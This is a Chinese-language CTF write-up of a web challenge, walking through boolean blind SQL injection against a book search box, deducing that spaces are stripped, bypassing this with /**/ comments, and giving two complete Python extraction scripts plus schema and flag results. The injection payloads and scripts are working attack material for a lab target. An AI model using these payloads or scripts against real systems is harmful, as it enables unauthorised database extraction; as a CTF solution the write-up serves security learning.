---
title: 丹特丽安の书架
date: 2026-12-15 16:23:00
updated: 2026-12-20 20:10:00
categories:
  - 2026极客
  - Web
tags:
  - SQL注入
  - 盲注
  - 脚本
description: web 困难
abbrlink: 966bed2
---

<!-- more -->

## 1. 信息收集

- 页面只有一个检索框和 5 本书，首页源码和 `assets/style.css` 里都没有额外提示
- 输入 `6` 返回 HIT「该书存在于书架之上」，输入 `7` 返回 MISS「未查询到本书相关信息」，库里存在没展示的第 6 行
- 回显只有这两种，不返回查询结果，只能按条件真假逐位猜，走布尔盲注
- `1a`、`1)` 也是 HIT，是 MySQL 把字符串前缀数字和数字列 `id` 比较，不能说明闭合
- `7-1` 返回 MISS：如果是数字型注入，`7-1` 会先算成 `6` 并命中，实际没有，说明输入在引号里
- `-- `、`-- -`、`--+` 全部 MISS：推测大概率是空格被删除 `--+` 在 URL 里解成 `-- `，空格被处理后剩 `--`，注释不成立
- `1'` 返回 MISS、`1'#` 返回 HIT，说明单引号闭合，`#` 可以注释掉后面的引号（URL 里编码成 `%23`）

## 2. 过滤定位

- `6'and 1=1#` MISS、`6'and '1'='1'#` HIT、`6'and '1'='2'#` MISS，注入成立
- 先怀疑数字被过滤：`6'and(1=1)#`、`6'and/**/1=1#` 都是 HIT，排除
- 再怀疑函数被禁：`6'and substr(database(),1,1)='s'#` MISS
  - 换成 `6'and/**/substr(database(),1,1)='s'#` 和 `6'and (substr(database(),1,1))='s'#` 都是 HIT，排除
- 对照实验：

| 输入 | 回显 | 说明 |
| --- | --- | --- |
| `1'and 1=1#` | MISS | 空格消失后成 `and1=1`，未知列 |
| `1'and(1=1)#` | HIT | 括号不需要空格分隔 |
| `1'and/**/substr(database(),1,1)='s'#` | HIT | 注释充当分隔符 |
| `6'and((select/**/'a b')='ab')#` | HIT | 字符串字面量里的空格也被删了 |
| `6'and((select/**/'a<Tab>b')='ab')#` | MISS | Tab 没被删，删的是半角空格 |
| `6'and((select/**/count(*) from security)=1)#` | HIT | `fromsecurity` 被当成别名，没有 FROM，结果恒为 1 |
| `6'and((select/**/count(*) from/**/security)=6)#` | HIT | 注释隔开后才是真正的 `FROM security`，6 行 |

- **原理**：过滤行为等价于在拼 SQL 前删掉 `id` 里的所有半角空格（`str_replace(' ', '', $id)` 一类），不是 WAF 关键字黑名单
  - 黑名单不会删字符串字面量里的空格，`'a b'='ab'` 为真说明处理发生在 SQL 执行之前
  - 空格是 SQL 的分隔符，`and 1`、`and substr`、`from security` 被删成 `and1`、`andsubstr`、`fromsecurity` 后语法或列名不成立，MySQL 报错，页面统一按 MISS 显示
  - 紧贴 `(`、引号或写 `/**/` 的位置本来就不需要空格，所以那些写法能正常执行
- **payload 规则**：需要空格的地方统一换成 `/**/`，注释统一用 `#`；`substr` / `substring` / `mid` / `hex` 没有被禁，`and substr(...)`、`and 1=1` 失败都是空格被删造成的

## 3. 解法一：like + binary + escape（最初没有系统测试黑名单的方法）
- 注意点：
  - `like` 不区分大小写：`6'and(database()like'S%')#` 为 HIT，`6'and(database()like/**/binary'S%')#` 为 MISS，改成小写 `'s%'` 才 HIT
  - `_` 在 `like` 里是通配符：`6'and('axb'like/**/binary'a_b')#` 为 HIT；加 `escape'!'` 写成 `'a!_b'` 才 MISS，`'a_b'` 才 HIT
- **原理**：
  - `binary` 强制按字节比较区分大小写；`escape` 指定转义符，把 `_`、`%` 和转义符本身转义
  - `esc` 要同时处理 `!`→`!!`、`_`→`!_`、`%`→`!%`，结果里出现 `!` 会被当成转义前缀
- **脚本**：

```python
import requests
import urllib3

urllib3.disable_warnings()

URL = "https://10087-bcc858be-3ff3-4ba3-ba6f-6f6477c387fa.challenge.ctfplus.cn/"
CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}-!@#$%^&*()+=[]:;,.?/|~`"

S = requests.Session()
S.verify = False
S.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"


def hit(cond):
    r = S.get(URL, params={"id": f"6'and({cond})#"}, timeout=10)
    return 'content="HIT"' in r.text


def esc(s):
    return s.replace("!", "!!").replace("_", "!_").replace("%", "!%")


def dump(expr):
    out = ""
    while True:
        for c in CHARS:
            if hit(f"({expr})like/**/binary'{esc(out + c)}%'escape'!'"):
                out += c
                print(out, flush=True)
                break
        else:
            return out


if __name__ == "__main__":
    print("db:", dump("select/**/database()"), flush=True)
    print("flag:", dump("select/**/syc_flag/**/from/**/security/**/where/**/id=6"), flush=True)
```

```text
db: syclover
flag: SYC{4704fbcc-020c-41b9-aafb-6ed2d8ffbc12}
```

## 4. 解法二：substr + ascii 二分

- 空格问题解决后 `substr`、`ascii` 都能直接用，不依赖 `like`
- 每个字符用 `ascii(substr(...,pos,1)) > mid` 二分，ASCII 32~126 固定 7 次请求，不用处理 escape 和大小写

```python
import requests
import urllib3

urllib3.disable_warnings()

URL = "https://10087-bcc858be-3ff3-4ba3-ba6f-6f6477c387fa.challenge.ctfplus.cn/"

S = requests.Session()
S.verify = False
S.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"


def hit(cond):
    r = S.get(URL, params={"id": f"6'and({cond})#"}, timeout=10)
    return 'content="HIT"' in r.text


def dump(expr):
    out = ""
    for pos in range(1, 200):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if hit(f"ascii(substr(({expr}),{pos},1))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        if lo == 32:
            break
        out += chr(lo)
        print(out, flush=True)
    return out


if __name__ == "__main__":
    print("db:", dump("select/**/database()"), flush=True)
    print("flag:", dump("select/**/syc_flag/**/from/**/security/**/where/**/id=6"), flush=True)
```

- 得到 flag

```text
db: syclover
flag: SYC{4704fbcc-020c-41b9-aafb-6ed2d8ffbc12}
```

## 5. 查询结果

| 查询 | 结果 |
| --- | --- |
| `select/**/database()` | `syclover` |
| `information_schema.tables`，`table_schema=database()` | `security` |
| `information_schema.columns`，`table_schema=database()` 且 `table_name='security'` | `id,title,author,description,syc_flag` |
| `count(*) from/**/security` | `6` |
| `syc_flag`，`id=1..5` | `syc1` ~ `syc5` |
| `syc_flag`，`id=6` | 真正的 flag |

拿到 flag

`SYC{4704fbcc-020c-41b9-aafb-6ed2d8ffbc12}`
